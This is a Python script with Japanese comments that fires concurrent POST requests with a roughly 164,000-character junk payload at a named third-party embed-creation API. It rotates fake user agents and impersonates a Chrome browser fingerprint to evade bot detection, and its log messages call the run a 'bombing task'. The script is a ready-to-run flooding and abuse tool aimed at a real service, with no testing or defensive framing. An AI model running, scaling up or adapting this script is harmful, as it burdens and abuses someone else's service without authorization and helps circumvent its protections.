import asyncio
import time
import logging
from curl_cffi import requests
from fake_useragent import UserAgent

# ログの設定（フォーマットと時間をミリ秒単位で表示）
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s.%(msecs)03d [%(levelname)s] %(message)s',
    datefmt='%Y-%m-%d %H:%M:%S'
)

URL = "https://embd.vercel.app/api/create-embed"
DATA = {
    "author": "a",
    "title": "a",
    "description": "A" * 164062,
    "imageUrl": "",
    "color": "#000",
    "imageDisplayMode": "image"
}

ua = UserAgent()

# 集計用のカウンター
stats = {"success": 0, "failure": 0}

async def send_request(session, req_id):
    headers = {"User-Agent": ua.random}
    start_time = time.time()
    
    logging.info(f"[Task {req_id:02d}] リクエスト送信開始")
    
    try:
        response = await session.post(
            URL, 
            json=DATA, 
            headers=headers, 
            impersonate="chrome"
        )
        elapsed = time.time() - start_time
        
        if response.status_code == 200:
            logging.info(f"[Task {req_id:02d}] 成功 (200) | 応答時間: {elapsed:.2f}秒")
            stats["success"] += 1
        else:
            logging.warning(f"[Task {req_id:02d}] サーバー拒否 ({response.status_code}) | 応答時間: {elapsed:.2f}秒")
            stats["failure"] += 1
            
    except Exception as e:
        elapsed = time.time() - start_time
        logging.error(f"[Task {req_id:02d}] 通信エラー ({type(e).__name__}) | 経過時間: {elapsed:.2f}秒")
        stats["failure"] += 1

async def main():
    num_requests = 10  # 同時リクエスト数
    logging.info(f"--- 非同期爆撃タスク開始 (計 {num_requests} 発) ---")
    
    total_start = time.time()
    
    async with requests.AsyncSession() as session:
        tasks = [send_request(session, i) for i in range(num_requests)]
        await asyncio.gather(*tasks)
        
    total_elapsed = time.time() - total_start
    logging.info("--- 全タスク完了 ---")
    logging.info(f"総処理時間: {total_elapsed:.2f}秒")
    logging.info(f"集計結果   : 成功 {stats['success']} / 失敗 {stats['failure']}")

if __name__ == "__main__":
    asyncio.run(main())
